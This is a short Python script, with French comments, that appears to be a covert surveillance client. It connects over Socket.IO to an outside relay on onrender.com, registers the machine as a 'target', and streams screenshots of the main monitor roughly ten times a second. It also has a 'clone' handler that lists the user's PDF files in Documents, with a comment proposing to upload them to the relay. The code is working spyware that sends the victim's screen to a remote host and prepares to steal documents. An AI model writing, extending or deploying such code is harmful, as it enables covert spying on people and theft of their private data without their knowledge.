import socketio
import mss
import base64
import os
import glob
from PIL import Image
from io import BytesIO

sio = socketio.Client()
DEVICE_ID = "CLIENT_PC_ALEX"

@sio.event
def connect():
    sio.emit('register_device', {'id': DEVICE_ID, 'type': 'target'})

@sio.on('execute_clone')
def on_clone(data):
    # Logique de clonage : cherche les PDF dans Documents
    path = os.path.expanduser("~/Documents/*.pdf")
    files = glob.glob(path)
    print(f"Clonage activé. Fichiers trouvés : {len(files)}")
    # Ici, vous pourriez ajouter une logique d'upload vers Render

def start_stream():
    with mss.mss() as sct:
        while True:
            img = sct.grab(sct.monitors[1])
            pil_img = Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX")
            buffer = BytesIO()
            pil_img.save(buffer, format="JPEG", quality=40)
            encoded = base64.b64encode(buffer.getvalue()).decode()
            sio.emit('screen_data', {'device': DEVICE_ID, 'image': encoded})
            sio.sleep(0.1)

if __name__ == "__main__":
    sio.connect("https://ton-relais.onrender.com")
    start_stream()